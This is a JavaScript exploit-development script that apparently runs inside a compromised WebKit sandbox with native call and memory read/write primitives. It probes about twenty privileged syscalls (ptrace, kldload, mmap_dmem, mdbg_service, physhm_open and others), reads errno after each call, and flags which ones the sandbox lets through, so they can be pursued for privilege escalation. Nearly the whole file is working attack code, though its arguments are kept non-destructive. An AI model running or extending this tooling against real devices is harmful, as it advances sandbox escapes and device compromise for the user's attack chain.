// Syscall-filter enumeration — which privileged/RW-relevant syscalls does the WebKit sandbox allow?
//
// mdbg_service (601) is confirmed CALLABLE, so the sandbox filter is permissive. This enumerates a
// curated set of R/W / escalation-relevant syscalls. For each: native_syscall(num, benign_args),
// then errno_now() back-to-back in poc_main's clean context (the dce_errnotest.js technique).
//   errno 78 (ENOSYS) => masked by sandbox OR an internal cap-62 gate returned ENOSYS (blocked).
//   any OTHER errno    => CALLABLE: the handler ran its logic => a live attack surface.
// All args are benign (0s / a scratch buffer / invalid ptr => EFAULT); destructive syscalls
// (thr_exit, thr_suspend-self, execve w/ real path) are deliberately excluded. Flushes per line so
// a hang loses minimal data.
//
// Beacons: SCEN.

function capture_retryable(msg) { return /NATIVE_RETURN_ADDRESS|STACK_CAPTURE/.test(msg); }
function sc(id, args) {
  for (let i = 0; i < 16; i++) {
    try { return Number(native_syscall(id, args)); }
    catch (e) { if (!capture_retryable(String((e && e.message) || e))) throw e; }
  }
  throw new Error('CAPTURE_RETRY_EXHAUSTED');
}
function errno_now() {
  let ep;
  for (let i = 0; i < 16; i++) {
    try { ep = native_call(native_context.targets.errno_fn, []); break; }
    catch (e) { if (!capture_retryable(String((e && e.message) || e))) throw e; if (i === 15) return { ptr: 0, val: 'cap-exhausted' }; }
  }
  const epn = typeof ep === 'bigint' ? Number(ep) : ep;
  if (!epn || epn <= 0x1000) return { ptr: epn, val: 'bad-ptr' };
  try {
    return { ptr: epn, val: read_uint32(read_memory(epn, 4, 'SCEN'), 0) };
  } catch (e) {
    return { ptr: epn, val: `read-fail:${e && e.message}` };
  }
}

// [num, name, args] — args benign. scratch buffer filled below.
let SC = null;

function poc_run() {
  return [];
}

function poc_main() {
  const scratch = malloc(0x200);
  for (let i = 0; i < 0x200; i += 8) write64(scratch + i, 0);
  const BAD = 0x0000414100000000; // invalid user ptr => EFAULT if deref'd

  // curated, non-destructive
  const list = [
    [26, 'ptrace', [0, 0, 0, 0]],
    [165, 'sysarch', [0, scratch]],
    [304, 'kldload', [BAD]],
    [477, 'mmap', [0, 0x4000, 1, 0x1002, -1, 0]],
    [533, 'jitshm_create', [0, 0x4000, 3]],
    [557, 'namedobj_create', [BAD, 0, 0]],
    [560, 'debug_init', [0, 0, 0]],
    [586, 'dmem_container', [0]],
    [601, 'mdbg_service(baseline)', [0, scratch, 0]],
    [605, 'workaround8849', [0, 0, 0]],
    [610, 'budget_get_ptype', [-1]],
    [624, 'get_vm_map_timestamp', [scratch, 0]],
    [628, 'mmap_dmem', [0, 0x4000, 0, 3, 0]],
    [629, 'physhm_open', [BAD, 0, 0, 0]],
    [634, 'thr_get_ucontext', [0, scratch]],
    [637, 'set_phys_fmem_limit', [0]],
    [649, 'dynlib_get_obj_member', [0, 0, scratch]],
    [656, 'dynlib_get_info_for_libdbg', [1, scratch]],
    [705, 'get_phys_page_size', [scratch]],
    [721, 'ampr_ctrl_debug', [0, 0, 0]],
  ];

  beacon('SCEN', `begin, scratch=0x${scratch.toString(16)}`);
  flush_beacons();
  for (const [num, name, args] of list) {
    let ret, err;
    try {
      ret = sc(num, args);
      err = errno_now();
    } catch (e) {
      beacon('SCEN', `${num} ${name}: THREW ${String(e).slice(0, 60)}`);
      flush_beacons();
      continue;
    }
    const callable = err.val !== 78 ? ' <== CALLABLE' : '';
    beacon('SCEN', `${num} ${name}: ret=${ret} errno=${err.val}${callable}`);
    flush_beacons();
  }
  beacon('SCEN', 'done. any "CALLABLE" (errno!=78) line = a reachable syscall to deep-dive.');
  flush_beacons();
}
